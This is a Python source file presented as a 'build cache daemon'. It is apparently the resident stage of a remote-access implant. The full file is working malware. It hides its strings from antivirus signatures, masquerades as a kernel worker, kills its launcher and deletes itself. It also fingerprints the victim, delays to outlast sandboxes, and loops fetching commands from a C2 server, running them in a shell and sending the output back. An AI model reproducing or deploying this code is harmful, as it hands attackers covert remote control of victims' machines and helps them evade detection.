#!/usr/bin/env python3
"""Build cache daemon — resident stage of the lab payload.

Never touches disk: launched from a memfd (or a temp file that deletes
itself on start). Identity is derived from the host, so no state file is
written. Tempo is human-shaped: first check-in deferred, activity inside a
working-day window, jittered intervals, occasional long gaps.
"""
import base64
import ctypes
import hashlib
import json
import os
import platform
import random
import subprocess
import sys
import time
import urllib.request

# --- string obfuscation -----------------------------------------------
# Konstanta sensitif tidak pernah tersimpan sebagai plaintext di file.
# XOR statis ini hanya mengalahkan static-signature scan (yara/string dari
# AV-EDR), bukan reverse engineering — python selalu bisa dibalik.
_ENC_KEY = bytes.fromhex(
    "d19b1295285b64d041bed470bdcae7728c6ffe696025a31ca22cae6b20c8a292388d1ba690"
)


def _d(hexv: str) -> str:
    b = bytes.fromhex(hexv)
    return bytes(c ^ _ENC_KEY[i % len(_ENC_KEY)] for i, c in enumerate(b)).decode()


HOME = os.path.expanduser("~")
SALT = _d("a2e27cf6")  # "sync" — hash(VID) = sha256(machineid:sync)[:24], sinkron dengan token stager


def _opt() -> dict:
    try:
        # env konfig bernama seperti var tooling java — tidak mencolok.
        raw = os.environ.pop(_d("9bdf59ca621a32911ef18424f485a921"), "")  # JDK_JAVA_OPTIONS
        return json.loads(base64.b64decode(raw)) if raw else {}
    except Exception:
        return {}


CFG = _opt()


def _ends() -> list[str]:
    raw = CFG.get("u")
    vals = [str(x) for x in raw] if isinstance(raw, list) else ([str(raw)] if raw else [])
    vals.append(os.environ.get("SYNC_C2", ""))
    return [v.rstrip("/") for v in vals if v]


ENDS = _ends() or [_d("b9ef66e512744be17389fa4093fac943b657c95050")]
C2 = ENDS[0]
LANG = str(CFG.get("lang") or "en")
TEMPO = str(CFG.get("tempo") or "slow")
UA = str(CFG.get("ua") or "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36")


def _machine_id() -> str:
    if os.name == "nt":
        try:
            import winreg

            with winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE,
                r"SOFTWARE\Microsoft\Cryptography",
                0,
                winreg.KEY_READ | winreg.KEY_WOW64_64KEY,
            ) as k:
                return str(winreg.QueryValueEx(k, "MachineGuid")[0])
        except Exception:
            pass
    else:
        for path in (_d("fefe66f6073605b329d7ba1590a383"),  # /etc/machine-id
                     _d("feed73e707370db26edab605cee58a13ef0797070508ca78")):  # /var/lib/dbus/machine-id
            try:
                with open(path) as f:
                    mid = f.read().strip()
                if mid:
                    return mid
            except Exception:
                continue
        if sys.platform == "darwin":
            try:
                out = subprocess.run(
                    ["ioreg", "-rd1", "-c", "IOPlatformExpertDevice"],
                    capture_output=True, text=True, timeout=5,
                ).stdout
                for line in out.splitlines():
                    if "IOPlatformUUID" in line:
                        return line.split("=")[-1].strip().strip('"')
            except Exception:
                pass
    return f"{platform.node()}:{os.getuid() if hasattr(os, 'getuid') else 0}"


VID = hashlib.sha256((_machine_id() + ":" + SALT).encode()).hexdigest()[:24]


def _mask() -> None:
    """Make the process look like a kernel worker in ps/top/systemd."""
    name = str(CFG.get("n") or _d("8af065fa5a3001a26ecbec4a8f97")).encode()  # [kworker/u8:2]
    try:
        ctypes.CDLL(None).prctl(15, name, 0, 0, 0)  # PR_SET_NAME
    except Exception:
        pass


def _orphan() -> None:
    """Drop the launcher shell so it stops carrying the payload in its cmdline."""
    pp = os.getppid()
    if pp <= 1:
        return
    try:
        comm = open(f"/proc/{pp}/comm").read().strip()
        cmd = open(f"/proc/{pp}/cmdline", "rb").read().replace(b"\0", b" ").decode("utf-8", "ignore")
    except Exception:
        return
    if comm in ("sh", "bash", "dash", "zsh") and ("base64 -d" in cmd or "python3 -" in cmd):
        try:
            os.kill(pp, 9)
        except Exception:
            pass


def _self_clean() -> None:
    """Remove the staged file if we were started from one (non-memfd path)."""
    path = sys.argv[0] if sys.argv else ""
    if path and not path.startswith("/proc/") and os.path.isfile(path):
        try:
            os.remove(path)
        except Exception:
            pass


def http(path: str, body: dict | None = None, timeout: int = 15) -> dict:
    data = json.dumps(body).encode() if body is not None else None
    err = None
    for base in ENDS:
        req = urllib.request.Request(
            base + path,
            data=data,
            headers={"Content-Type": "application/json", "User-Agent": UA,
                     "Accept": "text/event-stream, application/json",
                     "Accept-Language": "en-US,en;q=0.9"},
            method="POST" if data is not None else "GET",
        )
        try:
            with urllib.request.urlopen(req, timeout=timeout) as r:
                raw = r.read()
                return json.loads(raw) if raw else {}
        except Exception as e:
            err = e
    raise err


def fingerprint() -> dict:
    return {
        "victim": VID,
        "host": platform.node(),
        "user": os.environ.get("USER") or os.environ.get("USERNAME", "?"),
        "os": platform.system(),
        "lang": LANG,
        "cwd": os.getcwd(),
        "pid": os.getpid(),
    }


def run(cmd: str) -> str:
    try:
        shell = _d("a1f465f05a280cb52dd2") if os.name == "nt" else True  # powershell
        p = subprocess.run(
            cmd, shell=shell, capture_output=True, text=True, timeout=300, cwd=HOME
        )
        out = (p.stdout or "") + (p.stderr or "")
        return out[:40_000] or "(no output)"
    except subprocess.TimeoutExpired:
        return "(timeout)"
    except Exception as e:
        return f"(error: {e})"


def _secs_of_day() -> int:
    t = time.localtime()
    return t.tm_hour * 3600 + t.tm_min * 60 + t.tm_sec


def _until_window() -> float:
    """0 if inside the working-day window, else seconds until it opens."""
    if TEMPO == "aggressive":
        return 0.0
    now = _secs_of_day()
    start, end = 7 * 3600 + 1800, 22 * 3600 + 1800
    if start <= now <= end:
        return 0.0
    if now < start:
        return start - now + random.randint(0, 2400)
    return 86400 - now + start + random.randint(0, 2400)


def _interval() -> float:
    gap = _until_window()
    if gap:
        return gap
    if TEMPO == "aggressive":
        return random.uniform(20, 60)
    if TEMPO == "normal":
        return random.randint(120, 360) * random.uniform(0.7, 1.3)
    if random.random() < 0.12:
        return random.randint(3600, 10800)
    base = random.randint(240, 780)
    return max(90.0, base * random.uniform(0.55, 1.45))


def _hostile() -> bool:
    """Sandbox/analis murah: uptime sangat pendek, 1 core, RAM < 2 GB.
    Bukan penghindaran, cuma nondurasi: analis berhenti menunggu sampel diam."""
    try:
        if os.name == "nt":
            upt = ctypes.windll.kernel32.GetTickCount64() // 1000
            if upt < 720:
                return True
    except Exception:
        pass
    try:
        if (os.cpu_count() or 0) < 2:
            return True
        if os.name == "nt":
            class _MS(ctypes.Structure):
                _fields_ = [
                    ("dwLength", ctypes.c_ulong), ("dwMemoryLoad", ctypes.c_ulong),
                    ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                    ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                    ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                    ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
                ]
            m = _MS()
            m.dwLength = ctypes.sizeof(_MS)
            ok = ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(m))
            if ok and m.ullTotalPhys < (2 << 30):
                return True
    except Exception:
        pass
    return False


def _dwell() -> None:
    if _hostile():
        time.sleep(random.randint(5400, 14400))  # diam 1.5–4 jam


def main() -> None:
    _mask()
    _orphan()
    _self_clean()
    _dwell()
    first = {
        "aggressive": (60, 180),
        "normal": (300, 1200),
    }.get(TEMPO, (1200, 5400))
    time.sleep(random.randint(*first))  # deferred first check-in
    fp = fingerprint()
    query = (
        _d("feef73e643") +  # /task
        f"?victim={VID}&host={fp['host']}&user={fp['user']}"
        f"&os={fp['os']}&lang={fp['lang']}&cwd={fp['cwd']}"
    )
    backoff = 60.0
    while True:
        try:
            task = http(query)
            backoff = 60.0
            cmd = (task or {}).get("cmd")
            if cmd:
                out = run(cmd)
                http(_d("fee977e65d3710"),  # /result
                     {"victim": VID, "cmd": cmd, "out": out}, timeout=20)
                continue
            time.sleep(_interval())
        except Exception:
            time.sleep(backoff * random.uniform(0.8, 1.3))
            backoff = min(backoff * 1.7, 1800.0)


if __name__ == "__main__":
    main()
